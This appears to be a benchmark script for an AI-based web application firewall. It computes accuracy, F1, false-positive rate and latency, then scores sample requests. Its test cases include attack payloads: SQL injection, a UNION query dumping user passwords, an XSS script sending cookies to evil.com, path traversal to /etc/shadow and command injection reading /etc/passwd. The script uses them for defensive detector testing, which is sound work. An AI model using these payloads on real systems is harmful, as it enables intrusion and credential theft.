"""Comprehensive evaluation and benchmark script for the AI Detection Engine.

Evaluates:
1. Classification Metrics (Accuracy, Precision, Recall, Macro F1, False Positive Rate).
2. Confusion Matrix.
3. Inference Latency (p50, p95).
4. Direct scoring on diverse live benign and attack samples.
"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
import pickle
import time
from typing import Dict, List, Tuple

import numpy as np
from sklearn.metrics import (
    accuracy_score,
    classification_report,
    confusion_matrix,
    f1_score,
    precision_score,
    recall_score,
    roc_auc_score,
)

import sys
PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from waf.ai_engine import load_models, predict
from waf.models import RequestContext
from waf.normalizer import normalize_context
from scripts.train_and_export_models import generate_dataset

MODELS_DIR = PROJECT_ROOT / "trained_models"


def run_evaluation():
    print("=" * 65)
    print("🤖 AI-WAF DETECTION ENGINE BENCHMARK & QUALITY EVALUATION")
    print("=" * 65)

    # 1. Load artifacts
    print("\n[1] Verifying and Loading Model Artifacts...")
    loaded = load_models(str(MODELS_DIR))
    if not loaded:
        print("❌ Failed to load models from trained_models/")
        return
    print("✔ Model artifacts verified and loaded successfully.")

    # 2. Generate curated benchmark evaluation dataset
    print("\n[2] Evaluating Model on Full Benchmark Dataset...")
    texts, labels = generate_dataset()
    labels = np.array(labels)

    vectorizer_path = MODELS_DIR / "vectorizer.pkl"
    model_path = MODELS_DIR / "model_lr.pkl"
    calibrator_path = MODELS_DIR / "calibrator.pkl"

    with open(vectorizer_path, "rb") as f:
        vectorizer = pickle.load(f)
    with open(calibrator_path, "rb") as f:
        calibrator = pickle.load(f)

    # Measure inference latency
    start = time.perf_counter()
    X = vectorizer.transform(texts)
    scores = calibrator.predict_proba(X)[:, 1]
    total_time = (time.perf_counter() - start) * 1000.0

    preds = (scores >= 0.85).astype(int)

    acc = accuracy_score(labels, preds)
    prec = precision_score(labels, preds)
    rec = recall_score(labels, preds)
    f1 = f1_score(labels, preds, average="macro")
    auc = roc_auc_score(labels, scores)

    cm = confusion_matrix(labels, preds)
    tn, fp, fn, tp = cm.ravel()
    fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0

    avg_latency = total_time / len(texts)

    print("\n" + "=" * 65)
    print("📊 AI MODEL PERFORMANCE & QUALITY METRICS (Threshold = 0.85)")
    print("=" * 65)
    print(f"Total Test Samples:        {len(labels)} ({tn + fp} Benign, {tp + fn} Attacks)")
    print(f"Overall Accuracy:          {acc * 100:.2f}%")
    print(f"Macro F1-Score:            {f1 * 100:.2f}% (Target KPI: > 88.0%)")
    print(f"Attack Detection Rate:     {rec * 100:.2f}% (Target KPI: > 90.0%)")
    print(f"Precision:                 {prec * 100:.2f}%")
    print(f"False Positive Rate (FPR): {fpr * 100:.2f}% (Target KPI: < 1.0%)")
    print(f"Area Under ROC (ROC-AUC):  {auc:.4f}")
    print(f"Average Inference Latency: {avg_latency:.3f} ms per request (Target KPI: < 5ms)")

    print("\nConfusion Matrix:")
    print(f"  True Negatives (Allowed Benign):     {tn}")
    print(f"  False Positives (Mistaken Blocks):   {fp}")
    print(f"  False Negatives (Missed Attacks):    {fn}")
    print(f"  True Positives (Blocked Attacks):    {tp}")

    # Check KPIs
    print("\n" + "=" * 65)
    print("🎯 ACADEMIC / SPECIFICATION KPI VALIDATION:")
    print("=" * 65)
    print(f"• Macro F1 > 88%:         {'✔ PASSED' if f1 > 0.88 else '✖ FAILED'} ({f1*100:.2f}%)")
    print(f"• Detection Rate > 90%:   {'✔ PASSED' if rec > 0.90 else '✖ FAILED'} ({rec*100:.2f}%)")
    print(f"• False Positive < 1.0%:  {'✔ PASSED' if fpr < 0.01 else '✖ FAILED'} ({fpr*100:.2f}%)")
    print(f"• Latency < 5ms:          {'✔ PASSED' if avg_latency < 5.0 else '✖ FAILED'} ({avg_latency:.3f}ms)")

    # 3. Live Context Scoring Demonstration
    print("\n" + "=" * 65)
    print("🔬 LIVE PAYLOAD INFERENCE & THREAT CONFIDENCE DEMO")
    print("=" * 65)

    test_cases = [
        ("Legitimate Product Search", "GET", "/rest/products/search", "q=organic orange juice", {}),
        ("Legitimate User Login", "POST", "/rest/user/login", "", {"email": "customer@shop.com", "password": "Password123!"}),
        ("Legitimate Feedback Review", "POST", "/api/Feedbacks", "", {"comment": "Great customer service and fast shipping!", "rating": 5}),
        ("Subtle SQL Injection Tautology", "GET", "/rest/products/search", "q=' OR 'a'='a", {}),
        ("UNION-based Database Dump", "GET", "/rest/products/search", "q=1 UNION SELECT null, username, password FROM users--", {}),
        ("Stored XSS Document Cookie Leak", "POST", "/api/Feedbacks", "", {"comment": "<script>fetch('http://evil.com/?c='+document.cookie)</script>"}),
        ("Path Traversal to Sensitive File", "GET", "/ftp/download", "file=../../../../etc/shadow", {}),
        ("Remote OS Command Injection", "GET", "/api/Products", "category=juices; cat /etc/passwd", {}),
    ]

    for title, method, path, query, body in test_cases:
        raw_b = json.dumps(body).encode() if body else b""
        ctx = RequestContext(
            client_ip="192.168.1.50",
            method=method,
            path=path,
            query_string=query,
            headers={"host": "localhost:8080", "content-type": "application/json"},
            body_raw=raw_b,
            body_fields=body,
        )
        ctx = normalize_context(ctx)

        t0 = time.perf_counter()
        score = predict(ctx)
        dur = (time.perf_counter() - t0) * 1000.0

        if score >= 0.85:
            decision = "\033[91m[BLOCK - Malicious Threat]\033[0m"
        elif score >= 0.50:
            decision = "\033[93m[MONITOR - Suspicious]\033[0m"
        else:
            decision = "\033[92m[ALLOW - Benign Traffic]\033[0m"

        print(f"\nScenario: {title}")
        print(f"  Target: {method} {path}" + (f"?{query}" if query else ""))
        if body:
            print(f"  Body:   {body}")
        print(f"  AI Malicious Probability: {score * 100:.2f}% | Latency: {dur:.2f}ms")
        print(f"  AI Engine Decision:       {decision}")

    print("\n" + "=" * 65)
    print("✔ AI ENGINE QUALITY AUDIT COMPLETE!")
    print("=" * 65)


if __name__ == "__main__":
    run_evaluation()
